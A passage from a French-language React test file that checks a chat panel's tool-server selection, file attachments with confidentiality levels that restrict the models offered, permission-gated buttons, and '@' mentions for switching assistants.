    expect(screen.queryByText(OUTCOME_MESSAGES.not_found)).not.toBeInTheDocument()
  })
})

it('assistant: selects an external server, reloads models and announces unavailability once', async () => {
  const server = {id: 'tickets', name: 'Tickets', host: 'tools.example.com', level: 'confidential',
    tools: [{name: 'search', description: 'Search', kind: 'read'}]}
  const notice = ev('notice', {code: 'external_tools_unavailable', reason: 'unreachable'})
  const spy = chatBackend({
    'GET /api/tool-servers': json({available: true, servers: [server]}),
    [MODELS]: (call) => json(call.query.get('tool_server_id') === server.id ? CONFIDENTIAL : USABLE_DEFAULT_ONLY)(call),
    [STREAM]: sse(ev('metadata', {thread_id: THREAD, model: ref(QWEN_MODEL),
      tool_server: {id: server.id, name: server.name, host: server.host}}) + notice + notice + DONE),
  })
  render(<ChatPanel orgId={ORG} permissions={MEMBER} />)
  await openAdd()
  const picker = await screen.findByLabelText('Application')
  expect(picker).toHaveValue('')
  await userEvent.selectOptions(picker, server.id)
  await vi.waitFor(() => expect(callsTo(spy, MODELS).at(-1)?.query.get('tool_server_id')).toBe(server.id))
  // Closed, it still says where the messages may go (spec 016, FR-4).
  await userEvent.click(screen.getByRole('button', { name: 'Outils' }))
  expect(screen.getByText('Application : Tickets (tools.example.com)')).toBeVisible()
  expect(screen.getByText('Vos messages peuvent lui être envoyés.')).toBeVisible()
  await send('Search')
  expect(await screen.findByText(/Les outils externes sont indisponibles pour cette conversation/)).toBeVisible()
  expect(screen.queryByLabelText('Application')).not.toBeInTheDocument()
  expect(callsTo(spy, STREAM)[0].body).toMatchObject({tool_server_id: server.id, model_id: QWEN_MODEL.id})
})

describe('ChatPanel — fichiers joints (spec 017)', () => {
  const CAROLE: Permission[] = [...ALICE, 'attachments:add']
  const MODEL = ref(QWEN_MODEL)
  const LIST_FILES = `GET /api/conversations/${THREAD}/attachments`

  async function openWithFile(routes: Record<string, Handler | Handler[]>, level = 'Standard') {
    const spy = ragBackend(routes)
    render(<ChatPanel orgId={ORG} permissions={CAROLE} />)
    await userEvent.selectOptions(await screen.findByRole('combobox', { name: 'Assistant' }), 'rag')
    await screen.findByRole('group', { name: 'Bases de la conversation' })
    await userEvent.upload(screen.getByLabelText('Joindre un fichier'), pdf())
    await userEvent.click(screen.getByRole('button', { name: level }))
    return spy
  }

  it('sans base : le fichier crée la conversation, puis la question y va (FR-3, AC-2)', async () => {
    let answerFile: (response: Response) => void = () => {}
    const spy = await openWithFile({
      [ADD_RAG]: () => new Promise((resolve) => (answerFile = resolve)),
      [LIST_FILES]: json(listed(attachment())),
      [RAG_STREAM]: ANSWERED,
    })
    expect(screen.getByText('Sans base, seuls vos fichiers joints seront lus.')).toBeInTheDocument()
    // A question sent now would go without the file.
    await userEvent.type(screen.getByLabelText('Message'), 'Quel préavis ?')
    expect(sendButton()).toBeDisabled()
    await vi.waitFor(() => expect(callsTo(spy, ADD_RAG)).toHaveLength(1))
    answerFile(jsonResponse({ ...added(), conversation: { id: THREAD, model: MODEL } }, 201))

    expect(await screen.findByRole('list', { name: 'Fichiers joints' })).toHaveTextContent('Prêt')
    expect(screen.getByText('Aucune base : seuls vos fichiers joints sont lus.')).toBeInTheDocument()
    expect(screen.queryByRole('group', { name: 'Bases de la conversation' })).toBeNull()
    await userEvent.click(sendButton())
    await vi.waitFor(() => expect(callsTo(spy, RAG_STREAM)).toHaveLength(1))
    expect(callsTo(spy, RAG_STREAM)[0].body).toEqual({ message: 'Quel préavis ?', thread_id: THREAD })
    const [created] = callsTo(spy, ADD_RAG)
    expect(created.query.getAll('knowledge_base_ids')).toEqual([])
    expect(created.query.get('model_id')).toBe(OPUS_MODEL.id)
  })

  it('les modèles suivent le niveau du fichier (FR-19, AC-6)', async () => {
    const spy = await openWithFile(
      {
        [RAG_MODELS]: (call) =>
          json(call.query.get('confidential_attachment') === 'true' ? CONFIDENTIAL : STANDARD)(call),
        [ADD_RAG]: () => new Promise(() => {}), // on its way
      },
      'Confidentiel',
    )
    expect(await screen.findByText(QWEN_MODEL.display_name)).toBeInTheDocument()
    expect(screen.queryByRole('combobox', { name: 'Modèle' })).toBeNull()
    expect(callsTo(spy, RAG_MODELS).map((c) => c.query.get('confidential_attachment'))).toEqual([
      'false',
      'true',
    ])
    // Spec 047: it left only once a permitted model was known, and with it.
    await vi.waitFor(() => expect(callsTo(spy, ADD_RAG)).toHaveLength(1))
    expect(callsTo(spy, ADD_RAG)[0].query.get('model_id')).toBe(QWEN_MODEL.id)
  })

  it('refus confidentiel : « Nouvelle conversation » repart avec le fichier', async () => {
    await openWithFile({
      [ADD_RAG]: json({ ...added(), conversation: { id: THREAD, model: MODEL } }, 201),
      [LIST_FILES]: json(listed(attachment())),
      [`POST /api/conversations/${THREAD}/attachments`]: apiError(
        409,
        'conversation_model_not_confidential',
      ),
    })
    await screen.findByRole('list', { name: 'Fichiers joints' })
    await openAdd()
    await userEvent.upload(screen.getByLabelText('Joindre un fichier'), pdf('Secret.pdf'))
    await userEvent.click(screen.getByRole('button', { name: 'Confidentiel' }))
    await userEvent.click(await screen.findByRole('button', { name: 'Nouvelle conversation' }))

    expect(await screen.findByRole('group', { name: 'Bases de la conversation' })).toBeVisible()
    expect(screen.queryByRole('list', { name: 'Fichiers joints' })).toBeNull()
    expect(screen.getByRole('list', { name: 'Fichiers à joindre' })).toHaveTextContent('Secret.pdf')
  })

  it('déposer dans la conversation ; jamais avec l’assistant (FR-1, FR-30)', async () => {
    ragBackend({})
    render(<ChatPanel orgId={ORG} permissions={CAROLE} />)
    const field = await screen.findByLabelText('Message')
    const dataTransfer = { files: [pdf('Déposé.pdf')], types: ['Files'] }
    fireEvent.drop(field, { dataTransfer })
    expect(screen.queryByText('Déposé.pdf')).toBeNull()

    await userEvent.selectOptions(screen.getByRole('combobox', { name: 'Assistant' }), 'rag')
    await screen.findByRole('group', { name: 'Bases de la conversation' })
    fireEvent.drop(screen.getByLabelText('Message'), { dataTransfer })
    expect(screen.getByRole('list', { name: 'Fichiers à joindre' })).toHaveTextContent('Déposé.pdf')
  })

  it('sans attachments:add : pas de bouton (AC-1)', async () => {
    ragBackend({})
    render(<ChatPanel orgId={ORG} permissions={ALICE} />)
    await userEvent.selectOptions(await screen.findByRole('combobox', { name: 'Assistant' }), 'rag')
    await screen.findByRole('group', { name: 'Bases de la conversation' })
    expect(screen.queryByLabelText('Joindre un fichier')).toBeNull()
  })
})

describe('une question, et le reste à la demande (spec 016)', () => {
  const CAROLE: Permission[] = [...ALICE, 'configured_agents:use', 'attachments:add']
  const agentShown = () => screen.getByRole('combobox', { name: 'Assistant' })
  const field = () => screen.getByLabelText('Message')
  const agents = () => screen.queryAllByRole('option', { hidden: false }).filter((o) => o.tagName === 'LI')

  async function open(permissions: Permission[] = CAROLE) {
    const spy = ragBackend({
      'GET /api/configured-agents': json([AGENT_JURIDIQUE]),
      [`GET /api/configured-agents/${AGENT_JURIDIQUE.id}/models`]: json(USABLE_DEFAULT_ONLY),
    })
    render(<ChatPanel orgId={ORG} permissions={permissions} />)
    await screen.findByLabelText('Message')
    return spy
  }

  it('l’assistant : une question, le champ et le modèle ; le focus reste au champ (AC-1)', async () => {
    chatBackend({ [STREAM]: answer('Bonjour') })
    render(<ChatPanel orgId={ORG} permissions={MEMBER} />)
    expect(await screen.findByRole('heading', { name: 'Que voulez-vous savoir ?' })).toBeVisible()
    expect(await screen.findByText(OPUS_MODEL.display_name)).toBeVisible()
    expect(screen.queryByRole('button', { name: 'Outils' })).toBeNull()
    expect(basesOffered()).toBeNull()

    const before = field()
    await userEvent.type(before, 'Salut{Enter}')
    await screen.findByText('Bonjour')
    expect(field()).toBe(before)
    expect(before).toHaveFocus()
  })

  it('« Mes bases » passe à « Documents » avec le texte (AC-4)', async () => {
    await open()
    await userEvent.type(field(), 'Que dit le contrat')
    await openAdd()
    await userEvent.click(screen.getByRole('button', { name: 'Mes bases' }))
    expect(agentShown()).toHaveValue('rag')
    expect(field()).toHaveValue('Que dit le contrat')
    expect(await screen.findByRole('group', { name: 'Bases de la conversation' })).toBeVisible()
    expect(screen.getByRole('button', { name: 'Outils' })).toHaveFocus()

    // Whatever the way: the select keeps it too.
    await userEvent.selectOptions(agentShown(), 'assistant')
    expect(field()).toHaveValue('Que dit le contrat')
  })

  it('un fichier joint depuis l’assistant attend son niveau dans « Documents » (AC-4)', async () => {
    await open()
    await openAdd()
    await userEvent.upload(screen.getByLabelText('Joindre un fichier'), pdf())
    expect(agentShown()).toHaveValue('rag')
    expect(screen.getByRole('group', { name: 'Joindre Offre.pdf comme' })).toBeVisible()
    expect(screen.getAllByRole('list', { name: 'Fichiers à joindre' })).toHaveLength(1)
  })

  it.each([
    ['sans la permission de joindre', ALICE, ['Mes bases']],
    ['sans les bases', MEMBER, null],
  ] as const)('l’assistant, %s (AC-2)', async (_, permissions, offered) => {
    await open([...permissions])
    if (offered === null) {
      expect(screen.queryByRole('button', { name: 'Outils' })).toBeNull()
      return
    }
    await openAdd()
    expect(screen.getByRole('button', { name: offered[0] })).toBeVisible()
    expect(screen.queryByLabelText('Joindre un fichier')).toBeNull()
  })

  it('« @juri » puis Entrée change d’assistant, sans envoyer (AC-5)', async () => {
    const spy = await open()
    await userEvent.type(field(), 'Que dit @juri')
    expect(agents().map((o) => o.textContent)).toEqual([expect.stringMatching(/^Juridique/)])
    expect(field()).toHaveAttribute('aria-activedescendant', agents()[0].id)
    await userEvent.keyboard('{Enter}')
    expect(agentShown()).toHaveValue(AGENT_JURIDIQUE.id)
    expect(field()).toHaveValue('Que dit ')
    expect(field()).toHaveFocus()
    expect(spy.mock.calls.some(([, init]) => init?.method === 'POST')).toBe(false)
  })

  it('« @ » : flèches et Tab ; Échap ferme ; une adresse ne propose rien (AC-5)', async () => {
    await open()
    await userEvent.type(field(), '@')
    expect(agents()).toHaveLength(4)
    await userEvent.keyboard('{ArrowUp}{Tab}')
    expect(agentShown()).toHaveValue('rag')
    expect(field()).toHaveValue('')

    await userEvent.type(field(), '@as')
    expect(agents()).toHaveLength(1)
    await userEvent.keyboard('{Escape}')
    expect(agents()).toHaveLength(0)
    await userEvent.type(field(), 's')
    expect(agents()).toHaveLength(0)

    await userEvent.clear(field())
    await userEvent.type(field(), 'carole@as @analyste')
    expect(agents()).toHaveLength(0)
  })
})
